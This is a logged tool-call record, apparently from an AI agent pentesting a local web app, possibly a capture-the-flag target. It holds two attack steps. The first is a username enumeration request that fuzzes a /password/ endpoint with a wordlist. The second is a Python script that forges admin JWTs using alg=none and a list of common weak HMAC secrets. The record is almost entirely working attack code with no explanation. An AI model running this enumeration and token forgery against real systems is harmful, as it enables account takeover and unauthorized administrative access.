# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"enum_password_users","params":{"concurrent":10,"exclude-code":"404","fuzztag":true,"max-body-size":200,"max-requests":30,"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32936/password/{{params(u)}}","variables":{"u":["admin","root","john","johndoe","john.doe","alice","bob","user","guest","test1","test2","10032","1","administrator","support","trader","demo","manager","staff","operator"]}},"reason":"枚举存在的用户名，对比 200（存在）与 302 User not found","tool_name":"do_http_request"},{"identifier":"gen_jwt_tokens","params":{"command":"python3 - \u003c\u003c'EOF'\nimport base64,hmac,hashlib,json\n\ndef b64(d): return base64.urlsafe_b64encode(d).rstrip(b'=').decode()\n\npayloads={\n 'admin1':{'username':'admin','user_id':1,'user_type':'admin'},\n 'admin0':{'username':'admin','user_id':0,'user_type':'admin'},\n 'adminA':{'username':'administrator','user_id':10000,'user_type':'admin'},\n 'test_esc':{'username':'test','user_id':10032,'user_type':'admin'},\n}\nprint('--- alg none ---')\nh=b64(json.dumps({'alg':'none','typ':'JWT'},separators=(',',':')).encode())\nfor k,p in payloads.items():\n    print(k, h+'.'+b64(json.dumps(p,separators=(',',':')).encode())+'.')\nprint('--- hs256 weak secrets ---')\nsecrets=['secret','your-secret-key','dev','changeme','super-secret','flask-secret-key','trading','jwt-secret','password','test','admin','key','s3cr3t','supersecret','trading-platform','my-secret-key','SECRET_KEY']\nfor s in secrets:\n    hs=b64(json.dumps({'alg':'HS256','typ':'JWT'},separators=(',',':')).encode())\n    for k,p in payloads.items():\n        body=hs+'.'+b64(json.dumps(p,separators=(',',':')).encode())\n        sig=b64(hmac.new(s.encode(),body.encode(),hashlib.sha256).digest())\n        print(s,k,body+'.'+sig)\nEOF","timeout":30},"reason":"生成 alg=none 与常见弱密钥签名的 admin JWT，供后续伪造测试","tool_name":"bash"}],"identifier":"enum_usernames_and_jwt_material"}
```

